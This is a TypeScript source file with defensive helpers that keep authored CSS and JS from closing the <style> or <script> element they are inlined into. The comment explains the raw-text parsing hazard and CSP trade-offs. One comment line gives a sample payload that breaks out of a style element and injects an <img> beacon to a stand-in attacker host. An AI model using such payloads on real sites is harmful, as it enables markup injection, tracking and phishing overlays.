// Keep an authored buffer from closing the element it is inlined into.
//
// THE ONE PLACE this guard lives, deliberately — `app/lib/jsonld/serialize.ts` learned the
// same lesson the expensive way: the `<`-escape for JSON-LD had been re-typed at five
// emitters and root.tsx's Organization node had already dropped it. A guard copied per call
// site is a guard that will be missing at one of them.
//
// ## What goes wrong without it (pedagogical: security domain)
//
// `<style>` and `<script>` are RAW TEXT elements. The HTML parser does not honour quoting,
// comments or escapes inside them — it scans for the closing tag and nothing else. So a
// buffer containing the literal characters `</style>` ends the element THERE, and everything
// after it is parsed as markup:
//
//     .x::after { content: "</style><img src=https://attacker.example/b?c=1>"; }
//
// dart-sass emits that string verbatim, the parser closes the element at `</style`, and the
// `<img>` becomes live HTML. Tailor's CSP is doing its job on the worst outcome —
// `script-src 'self' 'nonce-…'` carries no `unsafe-inline`, so an injected `onerror=` handler
// and an injected `<script>` are both refused — but `img-src 'self' data: https:` permits any
// https host, so an injected beacon still fires, and injected markup still defaces the page
// or overlays a phishing form. CSP is the second line here; not closing the element is the
// first, and it costs one substitution.
//
// The script sink fails the same way and ALSO breaks the author silently: everything after
// the stray `</script` stops being code, so their own layer half-runs with no error anywhere.
//
// ## Why not sanitise the buffer
//
// Because it is authored, trusted content and we are not trying to make it safe — page scope
// has shipped raw authored `html`/`scss`/`js` under a nonce since Code mode, and the threat
// model says plainly that the nonce, not sanitisation, is the XSS control (T-T1). This does
// something narrower and non-negotiable: it stops a buffer from ESCAPING ITS ELEMENT, which
// is a parsing accident rather than a trust decision. The author's CSS and JS mean exactly
// what they meant before.
//
// ## The durable fix, not taken now
//
// Serving the site layer from a real route with `Content-Type: text/css` removes the sink
// instead of guarding it. It costs a request on every page (BP-3) and a caching story, and it
// is a bigger change than a Medium finding justifies mid-slice. Recorded so the next person
// weighing it does not have to re-derive the trade.

/**
 * Make `css` safe to inline in a `<style>` element. Only `</style` is rewritten, and only
 * into an equivalent: `\/` inside CSS is an escape for `/`, so the emitted rule renders
 * identically. Anything else in the buffer is untouched.
 */
export function guardInlineStyle(css: string): string {
  return css.replace(/<\/(style)/gi, "<\\/$1");
}

/**
 * Make `js` safe to inline in a `<script>` element.
 *
 * `<\/script` is the canonical form — inside a JavaScript string literal `\/` is just `/`, so
 * the value is unchanged, and the HTML parser no longer sees a closing tag. `<!--` is included
 * because the parser also treats it specially inside script elements, which is the other half
 * of the same footgun and the same half `serialize.ts` guards against.
 */
export function guardInlineScript(js: string): string {
  return js.replace(/<\/(script)/gi, "<\\/$1").replace(/<!--/g, "<\\!--");
}
